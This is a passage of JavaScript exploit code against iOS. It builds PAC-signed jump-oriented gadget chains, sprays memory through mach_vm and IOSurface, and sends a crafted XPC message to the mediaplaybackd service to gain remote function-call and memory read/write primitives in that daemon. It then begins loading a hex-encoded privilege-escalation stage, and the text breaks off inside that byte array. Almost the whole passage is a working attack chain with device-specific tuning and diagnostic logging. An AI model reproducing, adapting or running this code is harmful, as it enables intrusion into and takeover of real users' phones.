    let final_fcall_buf_local = surface_address + 0x400n;
    let final_fcall_args_local = surface_address + 0x500n;
    let nativefcall_buf_remote = surface_address_remote + 0x100n;
    let nativefcall_args_remote = surface_address_remote + 0x200n;
    let nativefcall_fcall_buf_remote = surface_address_remote + 0x300n;
    let final_fcall_buf_remote = surface_address_remote + 0x400n;
    let final_fcall_args_remote = surface_address_remote + 0x500n;
    let init_fcall = nativefcall_insert_fcall(surface_address, surface_address_remote, _4_fcalls, nativefcall_args_remote, false);
    let nativefcall_fcall_wrapper_pc = nativefcall_insert_fcall(nativefcall_buf_local, nativefcall_buf_remote, _4_fcalls, nativefcall_fcall_buf_remote, false);
    uwrite64(nativefcall_args_local, nativefcall_buf_remote);
    uwrite64(nativefcall_args_local + 0x18n, pacia(store_x0_x0 + 4n, 0x4EB9n));
    uwrite64(nativefcall_args_local + 0x20n, pacia(nativefcall_fcall_wrapper_pc, 0x76DFn));
    uwrite64(nativefcall_args_local + 0x28n, pacia(mov_x0_x22, 0x1558n));
    uwrite64(nativefcall_args_local + 0x30n, pacia(self_loop, 0x4F6Bn));
    let final_fcall_wrapper_pc = nativefcall_insert_fcall(final_fcall_buf_local, final_fcall_buf_remote, func_resolve("getpid").noPAC(), final_fcall_args_remote, true);
    uwrite64(nativefcall_fcall_buf_local, final_fcall_buf_remote);
    uwrite64(nativefcall_fcall_buf_local + 0x8n, pacia(self_loop, 0n));
    uwrite64(nativefcall_fcall_buf_local + 0x10n, nativefcall_buf_remote);
    uwrite64(nativefcall_fcall_buf_local + 0x18n, pacia(add_x22_0x90, 0x4EB9n));
    uwrite64(nativefcall_fcall_buf_local + 0x20n, pacia(str_x1_x2, 0x76DFn));
    uwrite64(nativefcall_fcall_buf_local + 0x28n, pacia(final_fcall_wrapper_pc, 0x1558n));
    uwrite64(nativefcall_fcall_buf_local + 0x30n, pacia(str_x1_x2 + 4n, 0x4F6Bn));
    uwrite64(final_fcall_buf_local + 0x28n, 0xcafedeadn);
    uwrite64(nativefcall_buf_local, pacia(self_loop, 0n));
    uwrite64(surface_address, pacia(init_fcall, 0n));
    LOG("[DIAG] setup_nativefcall_fcall: waiting for remote init");
    let wait_start = Date.now();
    let last_log = wait_start;
    while (uread64(final_fcall_buf_local + 0x28n) == 0xcafedeadn) {
      let now = Date.now();
      if (now - last_log > 5000) {
        LOG(`[DIAG] setup_nativefcall_fcall: still waiting... elapsed=${now - wait_start}ms`);
        last_log = now;
      }
      if (now - wait_start > 30000) {
        LOG("[DIAG] setup_nativefcall_fcall: TIMEOUT after 30s!");
        break;
      }
      usleep(1n);
    }
    LOG("[DIAG] setup_nativefcall_fcall: done, retval=" + uread64(final_fcall_buf_local + 0x28n).hex());
  }
  function reset_nativefcall(surface, x0_remote) {
    uwrite64(surface_address, pacia(self_loop, 0n));
  }
  // Multiple candidate addresses for spray landing in mediaplaybackd
  // The remote process may map spray at different addresses depending on iOS version
  const guess_address_candidates = [
    0x122604000n,  // original hardcoded address
  ];
  let guess_address = guess_address_candidates[0];
  let nativefcall_remote = 0n;
  const spray_sz = 1024n * 1024n * 1024n / 4n - PAGE_SIZE;
  function setup_guess_address(surface) {
    let kr = KERN_SUCCESS;
    let spray_address_ptr = new_uint64_t();
    kr = mach_vm_allocate(mach_task_self(), spray_address_ptr, spray_sz, VM_FLAGS_ANYWHERE);
    let spray_address = uread64(spray_address_ptr);
    let guess_address_local = spray_address;
    let guess_address_remote = guess_address;
    guess_address_local += 0x110n;
    guess_address_remote += 0x110n;
    let malloc_zones = func_resolve("malloc_zones");
    let nano_zone = uread64(uread64(malloc_zones));
    let nano_zone_ptr = malloc_zones + 0x8n;
    while (true) {
      if (nano_zone == uread64(nano_zone_ptr)) {
        break;
      } else {
        nano_zone_ptr += 8n;
      }
    }
    LOG(`malloc_zones: ${malloc_zones.hex()}`);
    LOG(`nano_zone_ptr: ${nano_zone_ptr.hex()}`);
    LOG(`[DIAG] setup_guess_address: spray at 0x${spray_address.toString(16)}, guess_address_local=0x${guess_address_local.toString(16)}`);
    let fake_obj_0 = guess_address_local;
    let fake_obj_1 = guess_address_local + 0x100n;
    let fake_malloc_zones = guess_address_local + 0x200n;
    let fake_obj_1_remote = guess_address_remote + 0x100n;
    let fake_malloc_zones_remote = guess_address_remote + 0x200n;
    uwrite64(fake_malloc_zones, fake_malloc_zones_remote);
    uwrite64(fake_malloc_zones + 0x68n, 0x1c000n);
    uwrite64(fake_malloc_zones + 0x90n, pacia(xpac(malloc_restore_0_gadget), 0xa9d9n));
    uwrite64(fake_obj_0 + 0x00n, fake_obj_1_remote);
    uwrite64(fake_obj_0 + 0x08n, 0n);
    uwrite64(fake_obj_0 + 0x18n, 2n);
    uwrite64(fake_obj_1 + 0x00n, fake_malloc_zones_remote);
    uwrite64(fake_obj_1 + 0x08n, malloc_zones);
    uwrite64(fake_obj_1 + 0x10n, 0x8000000000000000n);
    uwrite64(fake_obj_1 + 0x18n, 1n);
    let x0_local = fake_malloc_zones;
    let x0_remote = fake_malloc_zones_remote;
    uwrite64(x0_local + 48n, pacia(malloc_restore_1_gadget, 0n));
    uwrite64(x0_local + 56n, nano_zone_ptr - 0x8n);
    uwrite64(x0_local + 32n, x0_remote + 0x100n);
    x0_local = x0_local + 0x100n;
    x0_remote = x0_remote + 0x100n;
    uwrite64(x0_local + 0x10n, pacia(malloc_restore_2_gadget, x0_remote + 0x10n));
    uwrite64(x0_local + 32n, x0_remote + 0x20n);
    x0_local = x0_local + 0x20n;
    x0_remote = x0_remote + 0x20n;
    uwrite64(x0_local + 0x10n, pacia(malloc_restore_3_gadget, x0_remote + 0x10n));
    uwrite64(x0_local + 40n, malloc_zones);
    uwrite64(x0_local + 32n, x0_remote + 0x100n);
    x0_local = x0_local + 0x100n;
    x0_remote = x0_remote + 0x100n;
    nativefcall_remote = x0_remote;
    setup_nativefcall(surface, x0_local, nativefcall_remote);
    let lowest_power_of_two_size = round_down_power_of_two(spray_sz);
    for (let i = PAGE_SIZE; i < lowest_power_of_two_size; i *= 2n) {
      kr = mach_vm_copy(mach_task_self(), spray_address, i, spray_address + i);
      assert(kr == KERN_SUCCESS);
    }
    let remaining_size = spray_sz - lowest_power_of_two_size;
    if (remaining_size != 0n) {
      let remaining_copy_block_pages = 1n;
      let remaining_copy_block_size = remaining_copy_block_pages * PAGE_SIZE;
      for (let i = 0n; i < remaining_size; i += remaining_copy_block_size) {
        let dest_copy_addr = spray_address + lowest_power_of_two_size + i;
        kr = mach_vm_copy(mach_task_self(), spray_address, remaining_copy_block_size, dest_copy_addr);
        assert(kr == KERN_SUCCESS);
      }
    }
    let memory_object_ptr = calloc(1n, 8n);
    let memory_object_size_ptr = calloc(1n, 8n);
    uwrite64(memory_object_size_ptr, spray_sz);
    kr = mach_make_memory_entry_64(mach_task_self(), memory_object_size_ptr, spray_address, MAP_MEM_VM_SHARE | VM_PROT_DEFAULT, memory_object_ptr, MACH_PORT_NULL);
    assert(kr == KERN_SUCCESS);
    let memory_object_size = uread64(memory_object_size_ptr);
    assert(memory_object_size == spray_sz);
    let memory_object = uread64(memory_object_ptr);
    free(memory_object_size_ptr);
    free(memory_object_ptr);
    mach_vm_deallocate(mach_task_self(), spray_address, spray_sz);
    return memory_object;
  }
  function spray_guess_address(spray_memory_object, surface) {
    let kr = KERN_SUCCESS;
    let spray_address_ptr = new_uint64_t();
    kr = mach_vm_map(mach_task_self(), spray_address_ptr, spray_sz, 0n, VM_FLAGS_ANYWHERE, spray_memory_object, 0n, 1n, (VM_PROT_DEFAULT << 32n) + VM_PROT_DEFAULT, VM_INHERIT_NONE);
    assert(kr == KERN_SUCCESS);
    let spray_address = uread64(spray_address_ptr);
    reset_nativefcall(surface, nativefcall_remote);
    map_iosurface(surface);
    let endpoint_name = get_cstring("com.apple.coremedia.mediaplaybackd.sandboxserver.xpc");
    let block_impl = get_event_handler_block();
    let conn = xpc_connection_create_mach_service(endpoint_name, NULL, 0n);
    xpc_connection_set_event_handler(conn, block_impl);
    xpc_connection_activate(conn);
    let receivePort_ptr = new_uint64_t();
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, receivePort_ptr);
    let receivePort = uread32(receivePort_ptr);
    kr = mach_port_insert_right(mach_task_self(), receivePort, receivePort, MACH_MSG_TYPE_MAKE_SEND);
    let conn2 = xpc_connection_create_mach_service(endpoint_name, NULL, 0n);
    uwrite_bitsize(conn2 + 0x48n, receivePort, 32n);
    xpc_connection_set_event_handler(conn2, block_impl);
    xpc_connection_activate(conn2);
    let endpoint = xpc_endpoint_create(conn2);
    let msg = xpc_dictionary_create_empty();
    xpc_dictionary_set_uint64(msg, get_cstring(".Operation"), 0x2E6F7267n);
    xpc_dictionary_set_value(msg, get_cstring("MemoryOriginEndpoint"), endpoint);
    xpc_dictionary_set_uint64(msg, get_cstring("MemoryOriginServerToken"), 0x4242424243434343n);
    let ddata = dispatch_data_create(spray_address, spray_sz, 0n, block_impl);
    let data = xpc_data_create_with_dispatch_data(ddata);
    let n_spray_entries = 2n;
    if (wc_strcmp(device_machine, wc_get_cstring("iPhone12,8")) == 0n || wc_strcmp(device_machine, wc_get_cstring("iPhone11,8")) == 0n) {
      xpc_dictionary_set_value(msg, get_cstring("spray"), data);
      xpc_dictionary_set_value(msg, get_cstring("spray2"), data);
    } else {
      xpc_dictionary_set_value(msg, get_cstring("spray"), data);
      xpc_dictionary_set_value(msg, get_cstring("spray2"), data);
      xpc_dictionary_set_value(msg, get_cstring("spray3"), data);
      xpc_dictionary_set_value(msg, get_cstring("spray4"), data);
      n_spray_entries = 4n;
    }
    LOG(`[DIAG] spray_guess_address: spray_sz=0x${spray_sz.toString(16)}, n_entries=${n_spray_entries}, local_map=0x${spray_address.toString(16)}`);
    xpc_release(data);
    LOG(`Sending message...`);
    xpc_connection_send_message_with_reply(conn, msg, NULL, block_impl);
    xpc_release(msg);
    xpc_connection_cancel(conn);
    xpc_connection_cancel(conn2);
    mach_vm_deallocate(mach_task_self(), spray_address, spray_sz);
    LOG(`guess_address: ${guess_address.hex()}`);
    return guess_address;
  }
  function mpd_malloc(sz) {
    return mpd_fcall(CALLOC, sz, 1n);
  }
  function mpd_quick_ping(timeout_ms = 5000n) {
    let ret = mpd_fcall(CALLOC, 1n, 1n, 0n, 0n, 0n, 0n, 0n, 0n, timeout_ms);
    return ret !== 0xDEADn;
  }
  function mpd_is_alive() {
    let ret = mpd_fcall(CALLOC, 1n, 1n, 0n, 0n, 0n, 0n, 0n, 0n, 10000n);
    return ret !== 0xDEADn;
  }
  let mpd_memwrite_page_remote = 0n;
  let mpd_memwrite_page_local = 0n;
  function mpd_memwrite(remote_addr, local_addr, sz) {
    if (mpd_memwrite_page_remote == 0n) {
      mpd_memwrite_page_remote = surface_address_remote + PAGE_SIZE * 0x8n;
      mpd_memwrite_page_local = surface_address + PAGE_SIZE * 0x8n;
    }
    while (sz > 0n) {
      let tmp_sz = sz;
      if (sz > PAGE_SIZE) {
        tmp_sz = PAGE_SIZE;
      }
      memcpy(mpd_memwrite_page_local, local_addr, tmp_sz);
      mpd_fcall(MEMCPY, remote_addr, mpd_memwrite_page_remote, tmp_sz);
      sz -= tmp_sz;
      local_addr += tmp_sz;
      remote_addr += tmp_sz;
    }
  }
  function mpd_memread(local_addr, remote_addr, sz) {
    if (mpd_memwrite_page_remote == 0n) {
      mpd_memwrite_page_remote = surface_address_remote + PAGE_SIZE * 0x8n;
      mpd_memwrite_page_local = surface_address + PAGE_SIZE * 0x8n;
    }
    while (sz > 0n) {
      let tmp_sz = sz;
      if (sz > PAGE_SIZE) {
        tmp_sz = PAGE_SIZE;
      }
      mpd_fcall(MEMCPY, mpd_memwrite_page_remote, remote_addr, tmp_sz);
      memcpy(local_addr, mpd_memwrite_page_local, tmp_sz);
      sz -= tmp_sz;
      local_addr += tmp_sz;
      remote_addr += tmp_sz;
    }
  }
  function mpd_dump(addr, sz) {
    let data = calloc(1n, sz);
    mpd_memread(data, addr, sz);
    DUMP(data, sz);
  }
  function mpd_new_uint64(val) {
    let buf = mpd_malloc(0x8n);
    mpd_write64(buf, val);
    return buf;
  }
  function mpd_get_cstring(str) {
    if (typeof str === "string") {
      str = get_cstring(str);
    }
    let c_str_len = strlen(str);
    let mpd_c_str = mpd_malloc(c_str_len + 0x1n);
    mpd_memwrite(mpd_c_str, str, c_str_len);
    return mpd_c_str;
  }
  function mpd_create_cfstring(js_str) {
    return mpd_fcall(CFSTRINGCREATEWITHCSTRING, kCFAllocatorDefault, mpd_get_cstring(js_str), kCFStringEncodingUTF8);
  }
  function mpd_sel_registerName(cstr) {
    return mpd_fcall(SEL_REGISTERNAME, cstr);
  }
  function mpd_objc_getClass(class_name) {
    return mpd_fcall(OBJC_GETCLASS, class_name);
  }
  function mpd_objc_alloc_init(class_obj) {
    return mpd_fcall(OBJC_ALLOC_INIT, class_obj);
  }
  function mpd_objc_msgSend(...args) {
    return mpd_fcall(OBJC_MSGSEND, ...args);
  }
  function mpd_objc_msgSend_nowait(...args) {
    return mpd_fcall_noreturn(OBJC_MSGSEND, ...args);
  }
  function mpd_objc_msgSend_nowait_exit(...args) {
    return mpd_fcall_noreturn_exit(OBJC_MSGSEND, ...args);
  }
  function mpd_objectForKeyedSubscript(obj, key) {
    let cfstr = mpd_create_cfstring(key);
    let selector = mpd_sel_registerName(mpd_get_cstring("objectForKeyedSubscript:"));
    return mpd_objc_msgSend(obj, selector, cfstr);
  }
  function mpd_increase_stack_limit() {
    let tls = mpd_fcall(PTHREAD_SELF);
    LOG("[MPD] tls: " + tls.hex());
    mpd_write64(tls + 0xb0n, surface_address_remote + surface_size);
    mpd_write64(tls + 0xb8n, surface_address_remote + surface_size - fcall_stack_sz);
  }
  function mpd_evaluateScript(obj, jscript) {
    let selector = mpd_sel_registerName(mpd_get_cstring("evaluateScript:"));
    // Use 120s timeout — evaluateScript for large scripts (168KB) can take 15+ seconds
    // Default 15s timeout causes tcall thread corruption when it times out mid-execution
    return mpd_fcall_internal(OBJC_MSGSEND, obj, selector, jscript, 0n, 0n, 0n, 0n, 0n, false, false, 120000n);
  }
  function mpd_evaluateScript_long(obj, jscript, timeout_ms = 120000n) {
    // evaluateScript runs on MPD's fcall thread, blocking all other fcall requests.
    // So we can't poll the result via fcall while it's running.
    // Solution: fire via nowait, then sleep (busy loop with Date.now()),
    // then check result with a normal mpd_fcall after the sleep.
    let selector = mpd_sel_registerName(mpd_get_cstring("evaluateScript:"));
    mpd_objc_msgSend_nowait(obj, selector, jscript);
    LOG(`[MPD] evaluateScript_long: fired (nowait), waiting up to ${Number(timeout_ms)}ms...`);

    // Busy-wait without using fcall (which would block)
    let start = Date.now();
    let last_log = start;
    while (Date.now() - start < Number(timeout_ms)) {
      let elapsed = Date.now() - start;
      if (elapsed - (last_log - start) > 15000) {
        LOG(`[MPD] evaluateScript_long: still waiting... ${elapsed}ms elapsed`);
        last_log = Date.now();
      }
    }

    // After timeout, check if evaluateScript completed by reading IOSurface markers
    let m0 = uread64(surface_address + 0x3F00n);
    let m1 = uread64(surface_address + 0x3F08n);
    LOG(`[MPD] evaluateScript_long: done waiting, markers [0x3F00]=${m0.hex()} [0x3F08]=${m1.hex()}`);
    return 0n; // actual return value unknown (nowait), markers tell the story
  }
  function mpd_evaluateScript_nowait(obj, jscript) {
    let selector = mpd_sel_registerName(mpd_get_cstring("evaluateScript:"));
    return mpd_objc_msgSend_nowait(obj, selector, jscript);
  }
  function mpd_evaluateScript_nowait_exit(obj, jscript) {
    let selector = mpd_sel_registerName(mpd_get_cstring("evaluateScript:"));
    return mpd_objc_msgSend_nowait_exit(obj, selector, jscript);
  }
  function mpd_pacib(ptr, ctx) {
    return mpd_fcall(dyld_signPointer_gadget, ptr, 0n, 0n, ctx, 1n);
  }
  function mpd_setup_fcall_jopchain() {
    let jsvm_fcall_buff = mpd_malloc(PAGE_SIZE);
    let load_x1x3x8_args = jsvm_fcall_buff + 0x100n;
    let jsvm_fcall_args = jsvm_fcall_buff + 0x200n;
    mpd_write64(jsvm_fcall_buff + 0x0n, load_x1x3x8_args);
    mpd_write64(jsvm_fcall_buff + 0x8n, pacia(load_x1x3x8, 0n));
    mpd_write64(jsvm_fcall_buff + 0x10n, pacia(_CFObjectCopyProperty, 0n));
    mpd_write64(jsvm_fcall_buff + 0x40n, pacia(jsvm_isNAN_fcall_gadget2, 0n));
    mpd_write64(load_x1x3x8_args + 0x20n, load_x1x3x8_args + 0x40n);
    mpd_write64(load_x1x3x8_args + 0x28n, jsvm_fcall_args - 0x10n);
    mpd_write64(load_x1x3x8_args + 0x30n, pacia(0x41414141n, 0xC2D0n));
    mpd_write64(load_x1x3x8_args + 0x50n, pacia(fcall_14_args_write_x8, load_x1x3x8_args + 0x50n));
    return [jsvm_fcall_buff, load_x1x3x8_args + 0x30n, jsvm_fcall_args];
  }
  function spawn_pe() {
    LOG("[MPD] spawn_pe() called");
    LOG("[DIAG] spawn_pe: step 0 - prepare PE data");
    let pe_stage1_js_data = 0n;
    let pe_main_chunks = [];
    let pe_main_combined = '';
    let pe_post_js_data = 0n;
    if (integrated) {
      let pe_stage1_js_data_array = new Uint8Array([
        0x28, 0x28, 0x29, 0x20, 0x3d, 0x3e, 0x20, 0x7b, 0x0a, 0x20, 0x20, 0x63, 0x6f, 0x6e, 0x73, 0x74,
        0x20, 0x61, 0x62, 0x20, 0x3d, 0x20, 0x6e, 0x65, 0x77, 0x20, 0x41, 0x72, 0x72, 0x61, 0x79, 0x42,
        0x75, 0x66, 0x66, 0x65, 0x72, 0x28, 0x38, 0x29, 0x3b, 0x0a, 0x20, 0x20, 0x63, 0x6f, 0x6e, 0x73,
        0x74, 0x20, 0x75, 0x36, 0x34, 0x20, 0x3d, 0x20, 0x6e, 0x65, 0x77, 0x20, 0x42, 0x69, 0x67, 0x55,
        0x69, 0x6e, 0x74, 0x36, 0x34, 0x41, 0x72, 0x72, 0x61, 0x79, 0x28, 0x61, 0x62, 0x29, 0x3b, 0x0a,
        0x20, 0x20, 0x63, 0x6f, 0x6e, 0x73, 0x74, 0x20, 0x75, 0x33, 0x32, 0x20, 0x3d, 0x20, 0x6e, 0x65,
        0x77, 0x20, 0x55, 0x69, 0x6e, 0x74, 0x33, 0x32, 0x41, 0x72, 0x72, 0x61, 0x79, 0x28, 0x61, 0x62,
        0x29, 0x3b, 0x0a, 0x20, 0x20, 0x63, 0x6f, 0x6e, 0x73, 0x74, 0x20, 0x75, 0x38, 0x20, 0x3d, 0x20,
        0x6e, 0x65, 0x77, 0x20, 0x55, 0x69, 0x6e, 0x74, 0x38, 0x41, 0x72, 0x72, 0x61, 0x79, 0x28, 0x61,
        0x62, 0x29, 0x3b, 0x0a, 0x20, 0x20, 0x63, 0x6f, 0x6e, 0x73, 0x74, 0x20, 0x66, 0x36, 0x34, 0x20,
        0x3d, 0x20, 0x6e, 0x65, 0x77, 0x20, 0x46, 0x6c, 0x6f, 0x61, 0x74, 0x36, 0x34, 0x41, 0x72, 0x72,
        0x61, 0x79, 0x28, 0x61, 0x62, 0x29, 0x3b, 0x0a, 0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e, 0x74,
        0x2e, 0x66, 0x72, 0x6f, 0x6d, 0x44, 0x6f, 0x75, 0x62, 0x6c, 0x65, 0x20, 0x3d, 0x20, 0x66, 0x75,
        0x6e, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x20, 0x28, 0x76, 0x29, 0x20, 0x7b, 0x0a, 0x20, 0x20, 0x20,
        0x20, 0x66, 0x36, 0x34, 0x5b, 0x30, 0x5d, 0x20, 0x3d, 0x20, 0x76, 0x3b, 0x0a, 0x20, 0x20, 0x20,
        0x20, 0x72, 0x65, 0x74, 0x75, 0x72, 0x6e, 0x20, 0x75, 0x36, 0x34, 0x5b, 0x30, 0x5d, 0x3b, 0x0a,
        0x20, 0x20, 0x7d, 0x3b, 0x0a, 0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e, 0x74, 0x2e, 0x66, 0x72,
        0x6f, 0x6d, 0x42, 0x79, 0x74, 0x65, 0x73, 0x20, 0x3d, 0x20, 0x66, 0x75, 0x6e, 0x63, 0x74, 0x69,
        0x6f, 0x6e, 0x20, 0x28, 0x62, 0x79, 0x74, 0x65, 0x73, 0x29, 0x20, 0x7b, 0x0a, 0x20, 0x20, 0x20,
        0x20, 0x66, 0x6f, 0x72, 0x20, 0x28, 0x6c, 0x65, 0x74, 0x20, 0x69, 0x20, 0x3d, 0x20, 0x30, 0x3b,
        0x20, 0x69, 0x20, 0x3c, 0x20, 0x38, 0x3b, 0x20, 0x2b, 0x2b, 0x69, 0x29, 0x20, 0x7b, 0x0a, 0x20,
        0x20, 0x20, 0x20, 0x20, 0x20, 0x75, 0x38, 0x5b, 0x69, 0x5d, 0x20, 0x3d, 0x20, 0x62, 0x79, 0x74,
        0x65, 0x73, 0x5b, 0x69, 0x5d, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x7d, 0x0a, 0x20, 0x20, 0x20,
        0x20, 0x72, 0x65, 0x74, 0x75, 0x72, 0x6e, 0x20, 0x75, 0x36, 0x34, 0x5b, 0x30, 0x5d, 0x3b, 0x0a,
        0x20, 0x20, 0x7d, 0x3b, 0x0a, 0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e, 0x74, 0x2e, 0x70, 0x72,
        0x6f, 0x74, 0x6f, 0x74, 0x79, 0x70, 0x65, 0x2e, 0x68, 0x65, 0x78, 0x20, 0x3d, 0x20, 0x66, 0x75,
        0x6e, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x20, 0x28, 0x70, 0x61, 0x64, 0x4e, 0x75, 0x6d, 0x62, 0x65,
        0x72, 0x20, 0x3d, 0x20, 0x31, 0x36, 0x2c, 0x20, 0x70, 0x61, 0x64, 0x43, 0x68, 0x61, 0x72, 0x20,
        0x3d, 0x20, 0x30, 0x29, 0x20, 0x7b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x6c, 0x65, 0x74, 0x20, 0x73,
        0x20, 0x3d, 0x20, 0x27, 0x30, 0x78, 0x27, 0x20, 0x2b, 0x20, 0x74, 0x68, 0x69, 0x73, 0x2e, 0x74,
        0x6f, 0x53, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x28, 0x31, 0x36, 0x29, 0x2e, 0x70, 0x61, 0x64, 0x53,
        0x74, 0x61, 0x72, 0x74, 0x28, 0x70, 0x61, 0x64, 0x4e, 0x75, 0x6d, 0x62, 0x65, 0x72, 0x2c, 0x20,
        0x70, 0x61, 0x64, 0x43, 0x68, 0x61, 0x72, 0x29, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x5b, 0x5d,
        0x5b, 0x73, 0x5d, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x72, 0x65, 0x74, 0x75, 0x72, 0x6e, 0x20,
        0x73, 0x3b, 0x0a, 0x20, 0x20, 0x7d, 0x3b, 0x0a, 0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e, 0x74,
        0x2e, 0x70, 0x72, 0x6f, 0x74, 0x6f, 0x74, 0x79, 0x70, 0x65, 0x2e, 0x68, 0x65, 0x78, 0x50, 0x6c,
        0x61, 0x69, 0x6e, 0x20, 0x3d, 0x20, 0x66, 0x75, 0x6e, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x20, 0x28,
        0x70, 0x61, 0x64, 0x4e, 0x75, 0x6d, 0x62, 0x65, 0x72, 0x20, 0x3d, 0x20, 0x31, 0x36, 0x2c, 0x20,
        0x70, 0x61, 0x64, 0x43, 0x68, 0x61, 0x72, 0x20, 0x3d, 0x20, 0x30, 0x29, 0x20, 0x7b, 0x0a, 0x20,
        0x20, 0x20, 0x20, 0x6c, 0x65, 0x74, 0x20, 0x73, 0x20, 0x3d, 0x20, 0x74, 0x68, 0x69, 0x73, 0x2e,
        0x74, 0x6f, 0x53, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x28, 0x31, 0x36, 0x29, 0x2e, 0x70, 0x61, 0x64,
        0x53, 0x74, 0x61, 0x72, 0x74, 0x28, 0x70, 0x61, 0x64, 0x4e, 0x75, 0x6d, 0x62, 0x65, 0x72, 0x2c,
        0x20, 0x70, 0x61, 0x64, 0x43, 0x68, 0x61, 0x72, 0x29, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x5b,
        0x5d, 0x5b, 0x73, 0x5d, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x72, 0x65, 0x74, 0x75, 0x72, 0x6e,
        0x20, 0x73, 0x3b, 0x0a, 0x20, 0x20, 0x7d, 0x3b, 0x0a, 0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e,
        0x74, 0x2e, 0x70, 0x72, 0x6f, 0x74, 0x6f, 0x74, 0x79, 0x70, 0x65, 0x2e, 0x61, 0x73, 0x44, 0x6f,
        0x75, 0x62, 0x6c, 0x65, 0x20, 0x3d, 0x20, 0x66, 0x75, 0x6e, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x20,
        0x28, 0x29, 0x20, 0x7b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x75, 0x36, 0x34, 0x5b, 0x30, 0x5d, 0x20,
        0x3d, 0x20, 0x74, 0x68, 0x69, 0x73, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x72, 0x65, 0x74, 0x75,
        0x72, 0x6e, 0x20, 0x66, 0x36, 0x34, 0x5b, 0x30, 0x5d, 0x3b, 0x0a, 0x20, 0x20, 0x7d, 0x3b, 0x0a,
        0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e, 0x74, 0x2e, 0x70, 0x72, 0x6f, 0x74, 0x6f, 0x74, 0x79,
        0x70, 0x65, 0x2e, 0x6e, 0x6f, 0x50, 0x41, 0x43, 0x20, 0x3d, 0x20, 0x66, 0x75, 0x6e, 0x63, 0x74,
        0x69, 0x6f, 0x6e, 0x20, 0x28, 0x6f, 0x74, 0x68, 0x65, 0x72, 0x29, 0x20, 0x7b, 0x0a, 0x20, 0x20,
        0x20, 0x20, 0x72, 0x65, 0x74, 0x75, 0x72, 0x6e, 0x20, 0x74, 0x68, 0x69, 0x73, 0x20, 0x26, 0x20,
        0x30, 0x78, 0x37, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x6e, 0x3b, 0x0a, 0x20,
        0x20, 0x7d, 0x3b, 0x0a, 0x20, 0x20, 0x42, 0x69, 0x67, 0x49, 0x6e, 0x74, 0x2e, 0x70, 0x72, 0x6f,
        0x74, 0x6f, 0x74, 0x79, 0x70, 0x65, 0x2e, 0x61, 0x73, 0x49, 0x6e, 0x74, 0x33, 0x32, 0x73, 0x20,
        0x3d, 0x20, 0x66, 0x75, 0x6e, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x20, 0x28, 0x29, 0x20, 0x7b, 0x0a,
        0x20, 0x20, 0x20, 0x20, 0x75, 0x36, 0x34, 0x5b, 0x30, 0x5d, 0x20, 0x3d, 0x20, 0x74, 0x68, 0x69,
        0x73, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x63, 0x6f, 0x6e, 0x73, 0x74, 0x20, 0x6c, 0x6f, 0x20,
        0x3d, 0x20, 0x75, 0x33, 0x32, 0x5b, 0x30, 0x5d, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x63, 0x6f,
        0x6e, 0x73, 0x74, 0x20, 0x68, 0x69, 0x20, 0x3d, 0x20, 0x75, 0x33, 0x32, 0x5b, 0x31, 0x5d, 0x3b,
        0x0a, 0x20, 0x20, 0x20, 0x20, 0x6c, 0x65, 0x74, 0x20, 0x6e, 0x65, 0x77, 0x5f, 0x68, 0x69, 0x20,
        0x3d, 0x20, 0x68, 0x69, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x69, 0x66, 0x20, 0x28, 0x68, 0x69,
        0x20, 0x3e, 0x3d, 0x20, 0x30, 0x78, 0x38, 0x30, 0x30, 0x30, 0x30, 0x30, 0x30, 0x30, 0x29, 0x20,
        0x7b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x6e, 0x65, 0x77, 0x5f, 0x68, 0x69, 0x20, 0x3d,
        0x20, 0x68, 0x69, 0x20, 0x2d, 0x20, 0x30, 0x78, 0x31, 0x30, 0x30, 0x30, 0x30, 0x30, 0x30, 0x30,
        0x30, 0x20, 0x26, 0x20, 0x30, 0x78, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x3b, 0x0a,
        0x20, 0x20, 0x20, 0x20, 0x7d, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x6c, 0x65, 0x74, 0x20, 0x6e, 0x65,
        0x77, 0x5f, 0x6c, 0x6f, 0x20, 0x3d, 0x20, 0x6c, 0x6f, 0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x69,
        0x66, 0x20, 0x28, 0x6c, 0x6f, 0x20, 0x3e, 0x3d, 0x20, 0x30, 0x78, 0x38, 0x30, 0x30, 0x30, 0x30,
        0x30, 0x30, 0x30, 0x29, 0x20, 0x7b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x6e, 0x65, 0x77,
        0x5f, 0x6c, 0x6f, 0x20, 0x3d, 0x20, 0x6c, 0x6f, 0x20, 0x2d, 0x20, 0x30, 0x78, 0x31, 0x30, 0x30,
        0x30, 0x30, 0x30, 0x30, 0x30, 0x30, 0x20, 0x26, 0x20, 0x30, 0x78, 0x66, 0x66, 0x66, 0x66, 0x66,
